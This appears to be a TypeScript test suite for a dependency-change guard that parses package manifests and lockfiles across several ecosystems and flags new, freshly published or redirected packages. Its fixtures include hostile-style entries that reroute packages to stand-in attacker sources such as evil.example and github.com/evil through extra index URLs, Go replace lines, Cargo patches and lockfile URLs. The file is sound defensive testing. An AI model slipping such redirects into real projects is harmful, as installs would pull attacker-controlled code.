import { describe, expect, it } from "vite-plus/test";

import {
  changesIn,
  heldForPackages,
  newSourcesIn,
  type PackageChange,
  readManifest,
} from "./newPackages.ts";

const uses = (path: string, content: string) =>
  Object.fromEntries(readManifest(path, content)!.uses);

describe("readManifest", () => {
  it("lists outside packages by the name their registry knows, and leaves the project's own out", () => {
    expect(
      uses(
        "packages/a/package.json",
        JSON.stringify({
          name: "@acme/a",
          dependencies: { "@acme/b": "workspace:*", pad: "npm:left-pad@1.3.0", effect: "catalog:" },
          devDependencies: { local: "file:../local", vite: "^8.0.0" },
        }),
      ),
    ).toEqual({ "left-pad": "1.3.0", effect: "catalog:", vite: "^8.0.0" });
    expect(
      uses(
        "pnpm-workspace.yaml",
        "packages: [a]\ncatalog:\n  effect: 4.2.2\ncatalogs:\n  x: { y: 1.0.0 }",
      ),
    ).toEqual({ y: "1.0.0", effect: "4.2.2" });
    expect(
      uses(
        "Cargo.toml",
        '[dependencies]\nserde = "1"\nmine = { path = "../mine" }\n[target."cfg(unix)".dependencies]\nn = { package = "nix", version = "0.29" }',
      ),
    ).toEqual({ serde: "1", nix: "0.29" });
    expect(
      uses(
        "pyproject.toml",
        '[project]\ndependencies = ["Requests[socks]>=2.31 ; python_version > \'3.8\'"]\n[tool.poetry.dependencies]\npython = "^3.12"\nmy_lib = "1.0"',
      ),
    ).toEqual({ requests: ">=2.31", "my-lib": "1.0" });
    expect(uses("requirements-dev.txt", "# tools\n-r base.txt\nblack==24.1.0  # pinned\n")).toEqual(
      {
        black: "==24.1.0",
      },
    );
    expect(
      uses(
        "go.mod",
        "module github.com/me/app\n\ngo 1.24\n\nrequire (\n\tgithub.com/a/b v1.2.3\n\tgithub.com/c/d v0.1.0 // indirect\n)",
      ),
    ).toEqual({ "github.com/a/b": "v1.2.3" });
    expect(
      uses("Gemfile", "source 'https://rubygems.org'\ngem 'rails', '~> 8.0'\ngem \"puma\""),
    ).toEqual({ rails: "~> 8.0", puma: "" });
    expect(readManifest("package.json", "{ not json")).toBeNull();
  });
});

describe("heldForPackages", () => {
  const npm = (dependencies: Record<string, string>) =>
    readManifest("package.json", JSON.stringify({ dependencies }))!;
  const held = (
    before: Record<string, string>,
    after: Record<string, string>,
    ages: Record<string, number> = {},
  ) =>
    heldForPackages(
      changesIn(npm(before), npm(after)),
      ({ name }: PackageChange) => ages[name] ?? null,
    );

  it("holds a new package, one from an address, and a release only days old", () => {
    expect(held({ a: "1.0.0" }, { a: "1.0.0", b: "2.0.0" }, { b: 1.5 })).toContain(
      "b (published 1 day ago)",
    );
    expect(held({ a: "1.0.0" }, { a: "github:someone/a" })).toContain("an outside package");
    expect(held({ a: "1.0.0" }, { a: "1.0.1" }, { a: 0.2 })).toContain(
      "a to 1.0.1, published today",
    );
  });

  it("holds a package swapped through overrides or resolutions", () => {
    const swapped = (manifest: object) =>
      heldForPackages(
        changesIn(npm({ a: "1.0.0" }), {
          ...readManifest(
            "package.json",
            JSON.stringify({ dependencies: { a: "1.0.0" }, ...manifest }),
          )!,
        }),
        () => null,
      );
    for (const manifest of [
      { overrides: { a: "npm:other@1.0.0" } },
      { overrides: { b: { ".": "1.0.0", c: "git+https://example.com/other.git" } } },
      { resolutions: { "**/b": "https://example.com/other.tgz" } },
      { pnpm: { overrides: { "b@>=1": "npm:other@1.0.0" } } },
      { dependencies: { a: "gitlab:someone/a" } },
    ])
      expect(swapped(manifest)).toContain("an outside package");
    expect(swapped({ overrides: { b: "2.0.0", c: "$a" } })).toBeNull();
    expect(
      Object.fromEntries(
        readManifest("pnpm-workspace.yaml", 'overrides:\n  "x>@s/b@<2": github:someone/b')!.uses,
      ),
    ).toEqual({ "@s/b": "github:someone/b" });
  });

  it.each([
    [
      "go.mod",
      "require github.com/a/b v1.0.0",
      "replace github.com/a/b => github.com/evil/b v1.0.0",
    ],
    ["go.mod", "require github.com/a/b v1.0.0", "require github.com/evil/b v1.0.0 // tidy"],
    ["requirements.txt", "requests==2.31.0", "requests @ https://evil.example/requests.whl"],
    ["requirements.txt", "requests==2.31.0", "--extra-index-url https://evil.example/simple"],
    [
      "pyproject.toml",
      '[project]\ndependencies = ["requests"]',
      '[tool.uv.sources]\nrequests = { git = "https://evil.example/requests" }',
    ],
    [
      "pyproject.toml",
      '[project]\ndependencies = ["requests"]',
      '[[tool.uv.index]]\nurl = "https://evil.example/simple"',
    ],
    [
      "Cargo.toml",
      '[dependencies]\nserde = "1"',
      '[patch.crates-io]\nserde = { git = "https://evil.example/serde" }',
    ],
    ["Gemfile", "gem 'rails', '~> 8.0'", "gem 'rails', '~> 8.0', github: 'evil/rails'"],
    ["Gemfile", "gem 'rails'", "source 'https://evil.example'"],
  ])("holds a package %s sends elsewhere", (path, asked, more) => {
    const before = readManifest(path, `${asked}\n`)!;
    expect(
      heldForPackages(changesIn(before, readManifest(path, `${asked}\n${more}\n`)!), () => null),
    ).toContain("an outside package");
  });

  it("leaves the project's own code in place of a package alone", () => {
    const before = readManifest("go.mod", "require github.com/a/b v1.0.0")!;
    const after = readManifest(
      "go.mod",
      "require github.com/a/b v1.0.0\nreplace github.com/a/b => ../b",
    )!;
    expect(changesIn(before, after)).toEqual([]);
  });

  it("lets a removal and a move to a settled release through", () => {
    expect(held({ a: "1.0.0", b: "1.0.0" }, { a: "1.1.0" }, { a: 30 })).toBeNull();
    expect(held({ a: "1.0.0" }, { a: "1.1.0" })).toBeNull();
  });
});

describe("newSourcesIn", () => {
  const npm = (resolved: string) =>
    JSON.stringify(
      {
        packages: {
          "node_modules/a/node_modules/@acme/pad": {
            resolved,
            funding: { url: "https://github.com/sponsors/acme" },
          },
        },
      },
      null,
      2,
    );
  const pad = npm("https://registry.npmjs.org/@acme/pad/-/pad-1.0.0.tgz");

  it("leaves an ordinary update alone", () => {
    const next = npm("https://registry.npmjs.org/@acme/pad/-/pad-1.0.1.tgz");
    expect(newSourcesIn("package-lock.json", pad, next)).toEqual([]);
    expect(
      newSourcesIn(
        "Cargo.lock",
        null,
        'source = "registry+https://github.com/rust-lang/crates.io-index"',
      ),
    ).toEqual([]);
  });

  it.each([
    ["package-lock.json", npm("https://evil.example/pad.tgz"), "evil.example"],
    [
      "package-lock.json",
      npm("https://registry.npmjs.org/evil/-/evil-1.0.0.tgz"),
      "evil as @acme/pad",
    ],
    ["package-lock.json", npm("git+ssh://git@github.com/evil/pad.git#abc"), "github.com/evil/pad"],
    [
      "yarn.lock",
      '  resolved "https://codeload.github.com/evil/pad/tar.gz/abc"',
      "github.com/evil/pad",
    ],
    ["pnpm-lock.yaml", "    resolution: {tarball: https://evil.example/pad.tgz}", "evil.example"],
    ["bun.lock", '    "pad": ["pad@github:evil/pad#abc", {}, "x"],', "github.com/evil/pad"],
    ["Cargo.lock", 'source = "git+https://github.com/evil/pad?rev=a#a"', "github.com/evil/pad"],
    [
      "package-lock.json",
      '{"packages":{"node_modules/@acme/pad":{"resolved":"https:\\/\\/evil.example/pad.tgz"}}}',
      "evil.example",
    ],
    [
      "pnpm-lock.yaml",
      "{packages: {a: {resolution:\n {tarball:\n https://evil.example/a}}}}",
      "evil.example",
    ],
    ["uv.lock", 'sdist = { url = "https://evil.example/pad.tar.gz" }', "evil.example"],
  ])("names a swap in %s", (path, after, source) => {
    expect(newSourcesIn(path, path === "package-lock.json" ? pad : null, after)).toEqual([source]);
  });

  it("does not guess at an address written in code", () => {
    expect(
      newSourcesIn("pnpm-lock.yaml", null, 'tarball: "https:\\x2f\\x2fevil.example/a"'),
    ).toBeNull();
  });
});
